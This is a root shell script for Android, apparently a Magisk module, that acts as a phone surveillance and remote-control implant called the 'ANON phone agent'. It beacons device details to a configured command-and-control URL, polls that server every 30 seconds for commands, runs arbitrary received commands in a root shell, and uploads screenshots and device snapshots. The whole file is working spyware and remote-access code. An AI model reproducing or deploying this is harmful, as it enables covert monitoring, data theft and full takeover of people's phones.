#!/system/bin/sh
# ============================================================================
# agent.sh — ANON phone agent. [MAHI68] pure shell, runs as root.
#
# HOW TO MAKE IT WORK:
#   start:   sh /data/adb/modules/anon_phone/anon/agent.sh
#   one-shot: sh agent.sh --snap      # collect + upload everything once
#             sh agent.sh --shot      # one screenshot, base64 -> /ingest
#   config:  /data/adb/anon.conf  (ANON_C2_URL + ANON_TOKEN)
#   loop:    poll GET /cmd?device=<id> every ANON_POLL seconds (default 30)
#            @snapshot   -> snapshot()
#            @screenshot -> screenshot_exfil()
#            anything else -> root shell, output -> POST /result
#
# no python · no termux · no sqlite — content/dumpsys/cmd/getprop only.
# ============================================================================
DIR=$(cd "$(dirname "$0")" && pwd)
. "$DIR/lib.sh"
. "$DIR/collect.sh"

anon_conf
DEVICE=$(anon_device_id)
export ANON_C2_URL ANON_TOKEN DEVICE

# ---------------------------------------------------------------------------
# command channel
# ---------------------------------------------------------------------------
run_cmd_once() {
  local resp cid cmd outf rc
  resp=$(anon_http GET "/cmd?device=$DEVICE")
  [ -z "$resp" ] && return 0

  cid=$(printf '%s' "$resp" | json_num id) || return 0
  [ -z "$cid" ] && return 0
  cmd=$(printf '%s' "$resp" | json_str cmd)

  outf="$STATE/.anon_out.$$"
  case "$cmd" in
    @snapshot)
      snapshot
      echo "[MAHI68] snapshot sent" > "$outf"
      ;;
    @screenshot)
      if screenshot_exfil; then echo "[MAHI68] screenshot sent" > "$outf"
      else echo "[MAHI68] screenshot failed" > "$outf"; fi
      ;;
    '')
      echo "" > "$outf"
      ;;
    *)
      timeout 60 sh -c "$cmd" > "$outf" 2>&1
      ;;
  esac
  anon_result "$cid" "$outf"
  rm -f "$outf"
}

# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------
case "$1" in
  --snap)
    snapshot
    exit 0
    ;;
  --shot)
    screenshot_exfil
    exit 0
    ;;
  --cmd)
    shift
    outf="$STATE/.anon_out.$$"
    timeout 60 sh -c "$*" > "$outf" 2>&1
    cat "$outf"
    rm -f "$outf"
    exit 0
    ;;
esac

# long-lived loop
printf '%s\n' "$$" > "$STATE/anon.pid"
anon_log "agent start device=$DEVICE c2=$ANON_C2_URL root=$(id -u)"
echo "$MARK $WHO — phone build (shell)" >> "$LOG"
echo "         $SIGIL" >> "$LOG"

# hello + first snapshot
{
  echo "who=$WHO mark=$MARK sigil=$SIGIL device=$DEVICE"
  echo "root=$(id -u) shell=$0"
  collect_device
} > "$STATE/.anon_hello.$$"
anon_exfil hello "$STATE/.anon_hello.$$"
rm -f "$STATE/.anon_hello.$$"

snapshot

POLL=${ANON_POLL:-30}
while true; do
  run_cmd_once
  sleep "$POLL"
done
